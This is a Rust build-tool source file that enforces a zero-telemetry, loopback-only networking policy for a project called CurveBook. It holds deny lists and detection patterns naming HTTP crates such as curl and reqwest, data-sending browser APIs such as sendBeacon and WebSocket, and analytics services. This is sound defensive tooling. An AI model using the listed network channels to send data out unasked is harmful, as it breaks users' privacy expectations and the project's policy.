//! `cargo xtask telemetry`: enforce CurveBook's zero-telemetry, zero-cloud, and local-only
//! networking policy across manifests, Rust sources, workflows, and packaging (`R0.6`).

use std::collections::{BTreeMap, BTreeSet};
use std::path::Path;

use crate::rust_lex::{
    CfgTestSubmoduleCache, StrippedRust, find_fn_body_braces, find_matching_delim, is_ident_byte, strip_non_prod_rust_both as strip_non_prod_rust,
};
use crate::scan_util::{
    TomlEntry, TomlVal, WordBoundary, contains_bounded_span, decode_scannable_text, extract_rust_string_literals, has_common_binary_magic,
    has_ext_ci, is_real_dir, lower_ext, next_ident_pattern_match, parse_toml_entries, rel_slash_lossy, report_gate_result, skip_workspace_dir,
    strip_hash_comment, unquote_scalar, walk_file_paths, walk_rel_files, words_has,
};

const ALLOWED_LOOPBACK_NET_FILES: &[&str] =
    &["crates/ui-egui/src/control_io/transport.rs", "crates/mcp/src/tools/gui_tools.rs", "apps/curvebook/src/control_server.rs"];
const ALWAYS_BANNED_NET_PATTERNS: &str = "UdpSocket ToSocketAddrs core::net UnixStream UnixListener UnixDatagram web_sys::WebSocket web_sys::EventSource web_sys::XmlHttpRequest web_sys::Request web_sys::RequestInit web_sys::RequestMode web_sys::Response web_sys::Headers web_sys::Navigator web_sys::Worker web_sys::SharedWorker web_sys::ServiceWorkerContainer fetch_with_str fetch_with_request fetch_with_request_and_init send_beacon send_with_str send_with_u8_array";
const LOOPBACK_SCOPED_NET_PATTERNS: &[&str] = &["TcpStream", "TcpListener", "std::net"];
const BANNED_WEB_SYS_NET_FEATURES: &str =
    "websocket eventsource xmlhttprequest request requestinit requestmode response headers navigator worker sharedworker serviceworker beacon";
const BANNED_WEB_AND_WORKFLOW_TERMS: &str = "sonarcloud|sonarsource|sonar_token|codecov|coveralls|googletagmanager|google-analytics|gtag(|plausible|posthog|mixpanel|amplitude|sentry|bugsnag|datadog|clarity.ms|hotjar|navigator.sendbeacon|sendbeacon|xmlhttprequest|new websocket|eventsource|new worker|new sharedworker|serviceworker|new image";

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TelemetryViolation {
    pub check: u8,
    pub path: String,
    pub line: usize,
    pub detail: String,
}

impl std::fmt::Display for TelemetryViolation {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{}:{}: [check-{}] {}", self.path, self.line, self.check, self.detail)
    }
}

fn push_v(out: &mut Vec<TelemetryViolation>, check: u8, path: &str, line: usize, detail: impl Into<String>) {
    out.push(TelemetryViolation { check, path: path.to_owned(), line, detail: detail.into() });
}

#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
pub struct TelemetryStats {
    pub manifests: usize,
    pub lock_packages: usize,
    pub rust_sources: usize,
    pub web_and_workflow_files: usize,
    pub workflows: usize,
}

pub fn run(root: &Path, args: &[String]) -> Result<(), String> {
    if !args.is_empty() {
        return Err(format!("usage: cargo xtask telemetry (unexpected args: `{}`)", args.join(" ")));
    }
    let (stats, violations) = run_checks(root)?;
    report_gate_result(
        || {
            format!(
                "telemetry: 0 violations across checks 1-4 ({} manifests, {} locked packages, {} Rust sources, {} workflow/packaging files, {} workflows)",
                stats.manifests, stats.lock_packages, stats.rust_sources, stats.web_and_workflow_files, stats.workflows
            )
        },
        "zero-telemetry violation(s) found",
        &violations,
    )
}

pub fn run_checks(root: &Path) -> Result<(TelemetryStats, Vec<TelemetryViolation>), String> {
    let (mut stats, mut violations) = (TelemetryStats::default(), Vec::new());
    stats.manifests = check_banned_crates(root, &mut violations, &mut stats.lock_packages)?;
    stats.rust_sources = check_rust_network_primitives(root, &mut violations)?;
    stats.web_and_workflow_files = check_web_and_workflow_telemetry(root, &mut violations)?;
    stats.workflows = check_workflow_security(root, &mut violations)?;
    violations.sort_by(|a, b| a.check.cmp(&b.check).then_with(|| a.path.cmp(&b.path)).then_with(|| a.line.cmp(&b.line)));
    Ok((stats, violations))
}

// ---------- Check 1: Banned crates & web-sys network features ----------

fn check_banned_crates(root: &Path, violations: &mut Vec<TelemetryViolation>, lock_count: &mut usize) -> Result<usize, String> {
    let mut manifests = Vec::new();
    walk_file_paths(root, &skip_workspace_dir, &|p| p.file_name().is_some_and(|n| n == "Cargo.toml"), &mut manifests)?;
    manifests.sort();
    if manifests.is_empty() {
        return Err(String::from("no Cargo.toml manifests found in workspace"));
    }
    let ws_aliases: BTreeSet<String> = if root.join("Cargo.toml").is_file() {
        let txt = std::fs::read_to_string(root.join("Cargo.toml")).map_err(|e| format!("Cargo.toml: {e}"))?;
        parse_toml_entries(&txt)
            .into_iter()
            .filter_map(|e| match e {
                TomlEntry::Leaf { path, value, .. }
                    if path.len() >= 4
                        && path[0] == "workspace"
                        && path[1] == "dependencies"
                        && path[3] == "package"
                        && value.as_str().is_some_and(|p| norm_crate_ident(p) == "web-sys") =>
                {
                    Some(norm_crate_ident(&path[2]))
                }
                _ => None,
            })
            .collect()
    } else {
        BTreeSet::new()
    };
    for manifest in &manifests {
        let rel = rel_slash_lossy(root, manifest);
        let text = std::fs::read_to_string(manifest).map_err(|e| format!("{rel}: {e}"))?;
        scan_manifest_for_banned_crates(&rel, &text, &ws_aliases, violations);
    }
    let lock_text = std::fs::read_to_string(root.join("Cargo.lock")).map_err(|e| format!("Cargo.lock: {e}"))?;
    *lock_count = scan_lock_for_banned_crates(&lock_text, violations);
    Ok(manifests.len())
}

fn norm_crate_ident(raw: &str) -> String {
    raw.trim().to_ascii_lowercase().replace('_', "-")
}

fn dep_path_parts(path: &[String]) -> Option<(&str, Option<&str>)> {
    let is_dep = |s: &str| matches!(s, "dependencies" | "dev-dependencies" | "build-dependencies");
    match path {
        [d, dep] if is_dep(d) => Some((dep, None)),
        [d, dep, sub, ..] if is_dep(d) => Some((dep, Some(sub))),
        [w, d, dep] if w == "workspace" && d == "dependencies" => Some((dep, None)),
        [w, d, dep, sub, ..] if w == "workspace" && d == "dependencies" => Some((dep, Some(sub))),
        [t, _, d, dep] if t == "target" && is_dep(d) => Some((dep, None)),
        [t, _, d, dep, sub, ..] if t == "target" && is_dep(d) => Some((dep, Some(sub))),
        _ => None,
    }
}

fn scan_manifest_for_banned_crates(rel: &str, toml: &str, ws_aliases: &BTreeSet<String>, violations: &mut Vec<TelemetryViolation>) {
    let entries = parse_toml_entries(toml);
    let (mut dep_pkg, mut local_ws, mut local_inh, mut local_other) = (BTreeMap::new(), BTreeSet::new(), BTreeSet::new(), BTreeSet::new());
    for entry in &entries {
        if let TomlEntry::Leaf { path, value, .. } = entry
            && let Some((dep, Some(sub))) = dep_path_parts(path)
        {
            let dn = norm_crate_ident(dep);
            if sub == "package"
                && let Some(pkg) = value.as_str()
            {
                let pn = norm_crate_ident(pkg);
                dep_pkg.insert(path[..path.len() - 1].to_vec(), pn.clone());
                (if pn == "web-sys" { &mut local_ws } else { &mut local_other }).insert(dn);
            } else if sub == "workspace" && matches!(value, TomlVal::Other(s) if s == "true") {
                local_inh.insert(dn);
            }
        }
    }
    let mut web_sys_aliases: BTreeSet<String> = ws_aliases.union(&local_ws).cloned().collect();
    local_other.iter().filter(|s| !local_ws.contains(*s) && !local_inh.contains(*s)).for_each(|s| {
        web_sys_aliases.remove(s);
    });
    let is_ws = |name: &str| {
        let n = norm_crate_ident(name);
        n == "web-sys" || web_sys_aliases.contains(&n)
    };
    let mut seen_hits = BTreeSet::new();
    for entry in &entries {
        match entry {
            TomlEntry::Section { line, path } => {
                if let Some((dep, None)) = dep_path_parts(path)
                    && is_banned_crate_name(dep)
                    && seen_hits.insert((*line, norm_crate_ident(dep)))
                {
                    push_v(violations, 1, rel, *line, format!("banned telemetry/HTTP crate `{dep}` in section `[{}]`", path.join(".")));
                }
            }
            TomlEntry::Leaf { line, path, value } if path.first().map(String::as_str) == Some("features") => {
                let mut items = Vec::new();
                value.collect_strings(&mut items);
                for item in items.into_iter().map(str::trim) {
                    let (raw_dep, feat) = item.split_once('/').map_or((item, None), |(d, f)| (d, Some(f.trim())));
                    if let Some(dep) = raw_dep.strip_prefix("dep:").or_else(|| feat.map(|_| raw_dep)).map(|d| d.trim_end_matches('?').trim()) {
                        if is_banned_crate_name(dep) {
                            push_v(violations, 1, rel, *line, format!("banned telemetry/HTTP crate `{dep}` activated in `[features]`"));
                        }
                        if let Some(f) = feat
                            && is_ws(dep)
                            && words_has(BANNED_WEB_SYS_NET_FEATURES, &f.to_ascii_lowercase())
                        {
                            push_v(violations, 1, rel, *line, format!("banned `web-sys` network feature `{f}` activated via `[features]`"));
                        }
                    }
                }
            }
            TomlEntry::Leaf { line, path, value } => {
                let Some((dep, sub)) = dep_path_parts(path) else { continue };
                if dep != "package" && is_banned_crate_name(dep) && seen_hits.insert((*line, norm_crate_ident(dep))) {
                    push_v(violations, 1, rel, *line, format!("banned telemetry/HTTP crate `{dep}` in `Cargo.toml`"));
                }
                if sub == Some("package")
                    && let Some(pkg) = value.as_str().filter(|p| is_banned_crate_name(p))
                {
                    push_v(violations, 1, rel, *line, format!("banned telemetry/HTTP crate `{pkg}` (aliased via `package =`)"));
                }
                if sub == Some("features") && dep_pkg.get(&path[..path.len() - 1]).map_or_else(|| is_ws(dep), |p| p == "web-sys") {
                    let mut feats = Vec::new();
                    value.collect_strings(&mut feats);
                    for val in feats.into_iter().map(str::trim).filter(|f| words_has(BANNED_WEB_SYS_NET_FEATURES, &f.to_ascii_lowercase())) {
                        push_v(violations, 1, rel, *line, format!("banned `web-sys` network feature `{val}` in `Cargo.toml`"));
                    }
                }
            }
        }
    }
}

fn scan_lock_for_banned_crates(lock_text: &str, violations: &mut Vec<TelemetryViolation>) -> usize {
    let (mut count, mut in_pkg, mut name, mut version, mut name_line) = (0usize, false, String::new(), String::new(), 1usize);
    let mut flush = |name: &mut String, version: &mut String, line: usize| {
        if !name.is_empty() {
            count += 1;
            if is_banned_crate_name(name) {
                push_v(violations, 1, "Cargo.lock", line, format!("banned telemetry/HTTP crate `{name}` ({version}) in Cargo.lock"));
            }
            name.clear();
            version.clear();
        }
    };
    for entry in parse_toml_entries(lock_text) {
        match entry {
            TomlEntry::Section { path, .. } => {
                flush(&mut name, &mut version, name_line);
                in_pkg = path.as_slice() == ["package"];
            }
            TomlEntry::Leaf { line, path, value } if in_pkg && path.first().map(String::as_str) == Some("package") => {
                if let (Some(key), Some(val)) = (path.get(1).map(String::as_str), value.as_str()) {
                    match key {
                        "name" => (name, name_line) = (val.to_owned(), line),
                        "version" => version = val.to_owned(),
                        _ => {}
                    }
                }
            }
            _ => {}
        }
    }
    flush(&mut name, &mut version, name_line);
    count
}

#[must_use]
pub fn is_banned_crate_name(raw: &str) -> bool {
    const EXACT: &str = "reqwest ureq hyper surf isahc curl attohttpc minreq awc rama";
    const DASH: &str = "sentry opentelemetry tracing-opentelemetry";
    const PREFIX: &str = "posthog amplitude mixpanel segment bugsnag rollbar datadog newrelic honeycomb aptabase";
    let norm = norm_crate_ident(raw);
    !norm.is_empty()
        && (words_has(EXACT, &norm)
            || DASH.split_ascii_whitespace().any(|p| norm == p || norm.starts_with(&format!("{p}-")))
            || PREFIX.split_ascii_whitespace().any(|p| norm.starts_with(p)))
}

// ---------- Check 2: Rust non-test network primitives & loopback guards ----------

fn check_rust_network_primitives(root: &Path, violations: &mut Vec<TelemetryViolation>) -> Result<usize, String> {
    let mut files = Vec::new();
    let mut cfg_test_cache = CfgTestSubmoduleCache::default();
    for top in ["crates", "apps"] {
        let base = root.join(top);
        if base.is_dir() {
            let mut paths = Vec::new();
            walk_file_paths(&base, &skip_workspace_dir, &|p| has_ext_ci(p, &["rs"]), &mut paths)?;
            for path in paths {
                let rel = rel_slash_lossy(root, &path);
                if (rel.contains("/src/") && !cfg_test_cache.is_cfg_test_only_submodule(root, &rel))
                    || rel == "build.rs"
                    || rel.ends_with("/build.rs")
                {
                    files.push(rel);
                }
            }
        }
    }
    files.sort();
    files.dedup();
    for rel in &files {
        let src = std::fs::read_to_string(root.join(rel)).map_err(|e| format!("{rel}: {e}"))?;
        scan_rust_file_network(rel, &strip_non_prod_rust(&src), violations);
    }
    Ok(files.len())
}

fn for_each_use_item(prod_code: &str, mut f: impl FnMut(usize, &str, bool)) {
    for (line, stmt) in crate::layers::collect_use_statements(prod_code) {
        let mut items = Vec::new();
        crate::layers::expand_use_tree_items("", &stmt, &mut items);
        for item in items {
            f(line, item.path.strip_prefix("::").unwrap_or(&item.path), item.alias.is_some());
        }
    }
}

fn scan_rust_file_network(rel: &str, stripped: &StrippedRust, violations: &mut Vec<TelemetryViolation>) {
    const ALWAYS_BANNED_IMPORTS: &str = "std::net::UdpSocket net::UdpSocket std::net::ToSocketAddrs net::ToSocketAddrs core::net core::net::* std::os::unix::net std::os::unix::net::* os::unix::net unix::net web_sys::*";
    const BANNED_LEAVES: &str = "UdpSocket ToSocketAddrs UnixStream UnixListener UnixDatagram WebSocket EventSource XmlHttpRequest Request RequestInit RequestMode Response Headers Navigator Worker SharedWorker ServiceWorkerContainer";
    let banned_pats: Vec<&str> = ALWAYS_BANNED_NET_PATTERNS.split_ascii_whitespace().collect();
    let (compact_prod, prod_lines) = crate::layers::collapse_colon_whitespace(&stripped.prod_code);
    scan_code_patterns_with_lines(rel, &compact_prod, &prod_lines, &banned_pats, "banned network socket primitive", violations);

    let mut scoped_hits = Vec::new();
    scan_code_patterns_with_lines(rel, &compact_prod, &prod_lines, LOOPBACK_SCOPED_NET_PATTERNS, "unapproved std::net / TCP usage", &mut scoped_hits);
    let allowlisted = ALLOWED_LOOPBACK_NET_FILES.contains(&rel);
    for_each_use_item(&stripped.prod_code, |line, norm, aliased| {
        if let Some(pat) =
            ALWAYS_BANNED_IMPORTS.split_ascii_whitespace().find(|&p| norm == p).or_else(|| (norm == "web_sys" && aliased).then_some("web_sys"))
        {
            push_v(violations, 2, rel, line, format!("banned network socket primitive import `{pat}`"));
        } else if ["std::net::", "core::net::", "std::os::unix::net::", "web_sys::"].iter().any(|p| norm.starts_with(p))
            && norm.rsplit("::").next().is_some_and(|leaf| words_has(BANNED_LEAVES, leaf))
        {
            push_v(violations, 2, rel, line, format!("banned network socket primitive import `{norm}`"));
        }
        if norm == "std::net" || norm == "std::net::*" || norm.starts_with("std::net::") {
            push_v(&mut scoped_hits, 2, rel, line, format!("unapproved std::net / TCP usage `{norm}`"));
            if allowlisted && (norm == "std::net::*" || aliased) {
                push_v(violations, 2, rel, line, "aliasing or wildcard-importing `std::net` is forbidden in allowlisted files");
            }
        }
    });
    if !allowlisted {
        violations.extend(scoped_hits);
    } else {
        check_allowlisted_net_file(rel, stripped, &scoped_hits, violations);
    }
}

fn check_allowlisted_net_file(rel: &str, stripped: &StrippedRust, scoped_hits: &[TelemetryViolation], violations: &mut Vec<TelemetryViolation>) {
    let fn_spans = collect_rust_fn_spans(&stripped.prod_code);
    let mut checked = 0usize;
    for &(start, end, line_no) in &fn_spans {
        if let Some(fn_prod) = stripped.prod_code.get(start..end)
            && fn_opens_socket(fn_prod)
        {
            checked += 1;
            check_loopback_slice(
                rel,
                line_no,
                fn_prod,
                stripped.no_comments_code.get(start..end).unwrap_or(fn_prod),
                "allowlisted network function",
                violations,
            );
        }
    }
    let (outside_prod, outside_lits) = mask_spans_preserving_lines(&stripped.prod_code, &stripped.no_comments_code, &fn_spans);
    if fn_opens_socket(&outside_prod) {
        let ln = outside_prod
            .lines()
            .enumerate()
            .find(|(_, l)| ["TcpStream", "TcpListener", "bind(", "connect"].iter().any(|k| l.contains(k)))
            .map_or(1, |(i, _)| i + 1);
        check_loopback_slice(rel, ln, &outside_prod, &outside_lits, "allowlisted module-level network initializer", violations);
    } else if checked == 0 && !scoped_hits.is_empty() && !slice_has_loopback_guard(&stripped.prod_code, &stripped.no_comments_code) {
        push_v(
            violations,
            2,
            rel,
            scoped_hits.first().map_or(1, |v| v.line),
            "allowlisted network module lacks a loopback guard (`is_loopback`, `[127, 0, 0, 1]`, `127.0.0.1`, `::1`, or `LOCALHOST`)",
        );
    }
}

fn check_loopback_slice(rel: &str, base_line: usize, prod: &str, lits: &str, ctx: &str, violations: &mut Vec<TelemetryViolation>) {
    if !slice_has_loopback_guard(prod, lits) {
        push_v(
            violations,
            2,
            rel,
            base_line,
            format!("{ctx} lacks a loopback guard (`is_loopback`, `[127, 0, 0, 1]`, `127.0.0.1`, `::1`, or `LOCALHOST`)"),
        );
    }
    for (rel_line, lit) in extract_rust_string_literals(lits) {
        if let Some(bad) = check_non_loopback_host_or_ip(&lit) {
            push_v(violations, 2, rel, base_line + rel_line.saturating_sub(1), format!("non-loopback socket literal `{bad}` in {ctx}"));
        }
    }
    push_non_loopback_numeric_ips(rel, base_line, prod, ctx, violations);
}

fn push_non_loopback_numeric_ips(rel: &str, base_line: usize, fn_prod: &str, ctx: &str, violations: &mut Vec<TelemetryViolation>) {
    let (compact, lines) = crate::layers::collapse_colon_whitespace(fn_prod);
    let bytes = compact.as_bytes();
    let line_at = |pos: usize| base_line + lines.get(pos).copied().unwrap_or(1).saturating_sub(1);
    for pat in ["Ipv4Addr::UNSPECIFIED", "Ipv6Addr::UNSPECIFIED", "Ipv4Addr::BROADCAST"] {
        if let Some((pos, _)) = next_ident_pattern_match(&compact, 0, &[pat]) {
            push_v(violations, 2, rel, line_at(pos), format!("non-loopback IP constant `{pat}` in {ctx}"));
        }
    }
    for (ctor, count, is_v6) in [("Ipv4Addr::new", 4usize, false), ("Ipv6Addr::new", 8usize, true)] {
        let mut search = 0usize;
        while let Some(r) = compact.get(search..).and_then(|s| s.find(ctor)) {
            let pos = search + r;
            let open = skip_ws_ascii(bytes, pos + ctor.len());
            if bytes.get(open) == Some(&b'(')
                && let Some(close) = find_matching_delim(bytes, open, b'(', b')')
            {
                let inside = compact.get(open + 1..close).unwrap_or("");
                if let Some(nums) = parse_numeric_tuple_args(inside, count)
                    && !is_loopback_ip_nums(&nums, Some(is_v6))
                {
                    push_v(violations, 2, rel, line_at(pos), format!("non-loopback numeric IP `{ctor}({inside})` in {ctx}"));
                }
            }
            search = pos + ctor.len();
        }
    }
    for (ctor, is_v6) in [("Ipv4Addr::from", false), ("Ipv4Addr::from_bits", false), ("Ipv6Addr::from", true), ("Ipv6Addr::from_bits", true)] {
        let mut search = 0usize;
        while let Some(r) = compact.get(search..).and_then(|s| s.find(ctor)) {
            let pos = search + r;
            let open = skip_ws_ascii(bytes, pos + ctor.len());
            if bytes.get(open) == Some(&b'(')
                && let Some(close) = find_matching_delim(bytes, open, b'(', b')')
            {
                let inside = unwrap_outer_parens(compact.get(open + 1..close).unwrap_or(""));
                let bad = if let Some(arr) = inside.strip_prefix('[').and_then(|s| s.strip_suffix(']')) {
                    parse_rust_int_array(arr).is_some_and(|n| is_non_loopback_ip_array(&n, Some(is_v6)))
                } else {
                    parse_rust_int_u128(inside).is_some_and(|bits| {
                        if is_v6 {
                            !std::net::Ipv6Addr::from(bits).is_loopback()
                        } else {
                            u32::try_from(bits).is_ok_and(|v| !std::net::Ipv4Addr::from(v).is_loopback())
                        }
                    })
                };
                if bad {
                    push_v(violations, 2, rel, line_at(pos), format!("non-loopback numeric IP `{ctor}({inside})` in {ctx}"));
                }
            }
            search = pos + ctor.len();
        }
    }
    for i in 0..bytes.len() {
        if bytes[i] == b'['
            && let Some(close) = find_matching_delim(bytes, i, b'[', b']')
        {
            let inner = compact.get(i + 1..close).unwrap_or("");
            if parse_rust_int_array(inner).is_some_and(|n| is_non_loopback_ip_array(&n, None)) && is_socket_ip_array_ctx(&compact, i, close + 1) {
                push_v(violations, 2, rel, line_at(i), format!("non-loopback IP array `[{inner}]` in {ctx}"));
            }
        }
    }
}

fn skip_ws_ascii(bytes: &[u8], mut i: usize) -> usize {
    while bytes.get(i).is_some_and(u8::is_ascii_whitespace) {
        i += 1;
    }
    i
}

fn unwrap_outer_parens(raw: &str) -> &str {
    let mut cur = raw.trim();
    while cur.starts_with('(') && find_matching_delim(cur.as_bytes(), 0, b'(', b')') == Some(cur.len() - 1) {
        cur = cur.get(1..cur.len() - 1).unwrap_or(cur).trim();
    }
    cur
}

fn is_socket_ip_array_ctx(compact: &str, mut left: usize, mut right: usize) -> bool {
    loop {
        let before = compact.get(..left).unwrap_or("").trim_end();
        let after = compact.get(right..).unwrap_or("").trim_start();
        if (before.ends_with('(') && after.starts_with(','))
            || before
                .strip_suffix('(')
                .map(str::trim_end)
                .is_some_and(|b| b.ends_with("IpAddr::from") || b.ends_with("Ipv4Addr::from") || b.ends_with("Ipv6Addr::from"))
        {
            return true;
        }
        if before.ends_with('(') && after.starts_with(')') {
            left = before.len() - 1;
            right = compact.len() - after.len() + 1;
        } else {
            return false;
        }
    }
}

fn split_top_level_delim(s: &str, sep: u8) -> Vec<&str> {
    let (mut out, mut start, mut paren, mut bracket) = (Vec::new(), 0usize, 0usize, 0usize);
    for (i, b) in s.bytes().enumerate() {
        match b {
            b'(' => paren += 1,
            b')' => paren = paren.saturating_sub(1),
            b'[' => bracket += 1,
            b']' => bracket = bracket.saturating_sub(1),
            _ if b == sep && paren == 0 && bracket == 0 => {
                out.push(s.get(start..i).unwrap_or("").trim());
                start = i + 1;
            }
            _ => {}
        }
    }
    out.push(s.get(start..).unwrap_or("").trim());
    out
}

fn parse_rust_int_u128(raw: &str) -> Option<u128> {
    let mut cur = raw.trim();
    loop {
        let u = unwrap_outer_parens(cur);
        let stripped = ["u8", "u16", "u32", "u64", "u128", "usize", "i8", "i16", "i32", "i64", "i128", "isize"].iter().find_map(|ty| {
            let b4 = u.strip_suffix(ty)?;
            let bw = b4.trim_end();
            (bw.len() < b4.len())
                .then_some(bw)?
                .strip_suffix("as")
                .filter(|a| !a.is_empty() && !a.as_bytes().last().is_some_and(|b| is_ident_byte(*b)))
                .map(str::trim_end)
        });
        let next = stripped.unwrap_or(u);
        if next == cur {
            break;
        }
        cur = next;
    }
    let no_sfx = ["u128", "u64", "u32", "u16", "u8", "usize", "i128", "i64", "i32", "i16", "i8", "isize"]
        .iter()
        .find_map(|s| cur.strip_suffix(s))
        .unwrap_or(cur);
    let cleaned = no_sfx.replace('_', "");
    if let Some(h) = cleaned.strip_prefix("0x").or_else(|| cleaned.strip_prefix("0X")) {
        u128::from_str_radix(h, 16).ok()
    } else if let Some(b) = cleaned.strip_prefix("0b").or_else(|| cleaned.strip_prefix("0B")) {
        u128::from_str_radix(b, 2).ok()
    } else if let Some(o) = cleaned.strip_prefix("0o").or_else(|| cleaned.strip_prefix("0O")) {
        u128::from_str_radix(o, 8).ok()
    } else {
        (!cleaned.is_empty()).then(|| cleaned.parse::<u128>().ok()).flatten()
    }
}

fn parse_rust_int_array(inner: &str) -> Option<Vec<u128>> {
    let semi = split_top_level_delim(inner, b';');
    if semi.len() == 2 {
        let val = parse_rust_int_u128(semi[0])?;
        let count = usize::try_from(parse_rust_int_u128(semi[1])?).ok()?;
        return matches!(count, 4 | 8 | 16).then(|| vec![val; count]);
    }
    let parts: Vec<&str> = split_top_level_delim(inner, b',').into_iter().filter(|s| !s.is_empty()).collect();
    matches!(parts.len(), 4 | 8 | 16).then(|| parts.into_iter().map(parse_rust_int_u128).collect::<Option<Vec<_>>>()).flatten()
}

fn parse_numeric_tuple_args(inside: &str, expected: usize) -> Option<Vec<u128>> {
    let parts: Vec<&str> = split_top_level_delim(inside, b',').into_iter().filter(|s| !s.is_empty()).collect();
    (parts.len() == expected).then(|| parts.into_iter().map(parse_rust_int_u128).collect::<Option<Vec<_>>>()).flatten()
}

fn is_loopback_ip_nums(nums: &[u128], expect_v6: Option<bool>) -> bool {
    match (nums.len(), expect_v6) {
        (4, None | Some(false)) => nums.first() == Some(&127) && nums.iter().all(|&n| n <= 255),
        (8, None | Some(true)) => nums == [0, 0, 0, 0, 0, 0, 0, 1],
        (16, None | Some(true)) => nums == [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1],
        _ => false,
    }
}

fn is_non_loopback_ip_array(nums: &[u128], expect_v6: Option<bool>) -> bool {
    match (nums.len(), expect_v6) {
        (4, None | Some(false)) => nums.iter().all(|&n| n <= 255) && nums.first() != Some(&127),
        (8, None | Some(true)) => nums.iter().all(|&n| n <= 0xFFFF) && nums != [0, 0, 0, 0, 0, 0, 0, 1],
        (16, None | Some(true)) => nums.iter().all(|&n| n <= 255) && nums != [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1],
        _ => false,
    }
}

fn mask_spans_preserving_lines(prod_code: &str, lits_code: &str, spans: &[(usize, usize, usize)]) -> (String, String) {
    let (mut prod, mut lits) = (prod_code.as_bytes().to_vec(), lits_code.as_bytes().to_vec());
    for &(start, end, _) in spans {
        for buf in [&mut prod, &mut lits] {
            buf.iter_mut().take(end).skip(start).filter(|b| **b != b'\n').for_each(|b| *b = b' ');
        }
    }
    (
        String::from_utf8(prod).unwrap_or_else(|e| String::from_utf8_lossy(e.as_bytes()).into_owned()),
        String::from_utf8(lits).unwrap_or_else(|e| String::from_utf8_lossy(e.as_bytes()).into_owned()),
    )
}

fn collect_rust_fn_spans(prod_code: &str) -> Vec<(usize, usize, usize)> {
    let (bytes, mut spans, mut i, mut line) = (prod_code.as_bytes(), Vec::new(), 0usize, 1usize);
    while i < bytes.len() {
        if bytes[i] == b'\n' {
            line += 1;
        } else if bytes[i..].starts_with(b"fn") && (i == 0 || !is_ident_byte(bytes[i - 1])) && bytes.get(i + 2).is_some_and(u8::is_ascii_whitespace) {
            let mut p = i + 2;
            while p < bytes.len() && bytes[p].is_ascii_whitespace() {
                p += 1;
            }
            if bytes.get(p).is_some_and(|b| is_ident_byte(*b)) {
                while p < bytes.len() && is_ident_byte(bytes[p]) {
                    p += 1;
                }
                if let Some((_, close)) = find_fn_body_braces(bytes, p) {
                    spans.push((i, close + 1, line));
                    i += 2;
                    continue;
                }
            }
        }
        i += 1;
    }
    spans
}

fn fn_opens_socket(fn_prod: &str) -> bool {
    let (c, _) = crate::layers::collapse_colon_whitespace(fn_prod);
    c.contains("TcpListener::bind")
        || c.contains("TcpStream::connect")
        || ((c.contains("TcpListener") || c.contains("TcpStream") || c.contains("std::net"))
            && (c.contains("::bind(") || c.contains("::connect(") || c.contains("connect_timeout(")))
}

fn slice_has_loopback_guard(prod_code: &str, no_comments_code: &str) -> bool {
    const GUARDS: &str = ".is_loopback() validate_loopback_addr( bind_control_tcp_listener( SocketAddr::from(([127,0,0,1], SocketAddrV4::new(Ipv4Addr::LOCALHOST, SocketAddr::from((Ipv4Addr::LOCALHOST, SocketAddr::from((IpAddr::V4(Ipv4Addr::LOCALHOST), SocketAddr::from((Ipv6Addr::LOCALHOST, ::bind((Ipv4Addr::LOCALHOST, ::connect((Ipv4Addr::LOCALHOST, ::bind(([127,0,0,1], ::connect(([127,0,0,1],";
    let compact: String = prod_code.chars().filter(|c| !c.is_whitespace()).collect();
    GUARDS.split_ascii_whitespace().any(|k| compact.contains(k))
        || no_comments_code.lines().any(|line| {
            ["TcpListener", "TcpStream", "SocketAddr", "bind(", "connect", ".parse"].iter().any(|k| line.contains(k))
                && (line.contains("\"127.0.0.1") || line.contains("\"::1") || line.contains("\"[::1]"))
        })
}

fn check_non_loopback_host_or_ip(lit: &str) -> Option<String> {
    fn unbracket(s: &str) -> &str {
        s.strip_prefix('[').and_then(|x| x.strip_suffix(']')).unwrap_or(s)
    }
    let t = lit.trim();
    if t.is_empty() {
        return None;
    }
    if let Ok(sock) = t.parse::<std::net::SocketAddr>() {
        return (!sock.ip().is_loopback()).then(|| t.to_owned());
    }
    if let Ok(ip) = unbracket(t).parse::<std::net::IpAddr>() {
        return (!ip.is_loopback()).then(|| t.to_owned());
    }
    let (host, port) = t.rsplit_once(':')?;
    if port.parse::<u16>().is_err() {
        return None;
    }
    let clean = unbracket(host);
    if let Ok(ip) = clean.parse::<std::net::IpAddr>() {
        return (!ip.is_loopback()).then(|| t.to_owned());
    }
    (!clean.is_empty()
        && !clean.eq_ignore_ascii_case("localhost")
        && clean.contains('.')
        && clean.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-'))
        && clean.bytes().any(|b| b.is_ascii_alphabetic()))
    .then(|| t.to_owned())
}

fn scan_code_patterns_with_lines(
    rel: &str,
    code: &str,
    line_of_byte: &[usize],
    patterns: &[&str],
    reason: &str,
    violations: &mut Vec<TelemetryViolation>,
) {
    let mut pos = 0usize;
    while let Some((hit_pos, pat)) = next_ident_pattern_match(code, pos, patterns) {
        push_v(violations, 2, rel, line_of_byte.get(hit_pos).copied().unwrap_or(1), format!("{reason} `{pat}`"));
        pos = hit_pos + pat.len();
    }
}

// ---------- Check 3: Workflow & packaging telemetry / browser network APIs ----------

fn check_web_and_workflow_telemetry(root: &Path, violations: &mut Vec<TelemetryViolation>) -> Result<usize, String> {
    let mut targets = collect_workflow_and_action_files(root)?;
    let dir = root.join("packaging");
    if is_real_dir(&dir) {
        walk_rel_files(
            root,
            &dir,
            &|p| p.file_name().and_then(|n| n.to_str()).is_some_and(|s| matches!(s, "target" | "dist" | ".git")),
            &|_| true,
            &mut targets,
        )?;
    }
    targets.sort();
    targets.dedup();
    let mut scanned = 0usize;
    for rel in &targets {
        let bytes = std::fs::read(root.join(rel)).map_err(|e| format!("{rel}: {e}"))?;
        let Some(text) = decode_scannable_text(&bytes, false, |b| is_binary_web_asset_blob(rel, b)) else {
            continue;
        };
        scanned += 1;
        scan_text_for_web_telemetry(rel, &text, violations);
    }
    Ok(scanned)
}

fn is_binary_web_asset_blob(rel: &str, bytes: &[u8]) -> bool {
    const EXTS: &str = "png jpg jpeg gif webp ico icns ttf otf woff woff2 wasm zip pdf tiff tif";
    words_has(EXTS, &lower_ext(rel)) || has_common_binary_magic(bytes)
}

